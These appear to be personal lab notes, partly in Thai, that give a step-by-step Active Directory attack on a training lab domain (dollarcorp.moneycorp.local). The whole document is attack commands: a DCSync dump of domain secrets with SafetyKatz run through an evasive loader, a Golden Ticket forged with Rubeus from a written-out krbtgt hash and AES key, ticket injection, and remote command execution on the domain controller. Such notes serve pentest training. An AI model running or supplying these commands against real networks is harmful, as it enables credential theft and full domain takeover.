	**Extract secrets from the domain controller of dollarcorp.**
```Powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /all /csv" "exit"
```

**Using the secrets of krbtgt account, create a Golden ticket.**
```powershell
Rubeus.exe golden /user:Administrator /domain:DOLLARCORP.MONEYCORP.LOCAL /sid:S-1-5-21-719815819-3726368948-3917688648 /krbtgt:4e9815869d2090ccfca61c1fe0d23986 /ptt
```

**Use the Golden ticket to (once again) get domain admin privileges from a machine.**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden /aes256:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /printcmd
```

เก็บอันนี้ไว้ (มันพิมพ์มาให้หลังจากรันคำสั่งด้านบน)
```powershell
C:\AD\Tools\Loader.exe Evasive-Golden /aes256:154CB6624B1D859F7080A6615ADC488F09F92843879B3D914CBCB5A8C3CDA848 /user:Administrator /id:500 /pgid:513 /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /pwdlastset:"11/11/2022 6:34:22 AM" /minpassage:1 /logoncount:3156 /netbios:dcorp /groups:544,512,520,513 /dc:DCORP-DC.dollarcorp.moneycorp.local /uac:NORMAL_ACCOUNT,DONT_EXPIRE_PASSWORD
```

เพิ่ม -path C:\AD\Tools\Rubeus.exe -args evasive-golden และ /ptt ต่อท้าย
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden /aes256:154CB6624B1D859F7080A6615ADC488F09F92843879B3D914CBCB5A8C3CDA848 /user:Administrator /id:500 /pgid:513 /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /pwdlastset:"11/11/2022 6:34:22 AM" /minpassage:1 /logoncount:3156 /netbios:dcorp /groups:544,512,520,513 /dc:DCORP-DC.dollarcorp.moneycorp.local /uac:NORMAL_ACCOUNT,DONT_EXPIRE_PASSWORD /ptt
```

```
winrs -r:dcorp-dc cmd /c "whoami && hostname"
```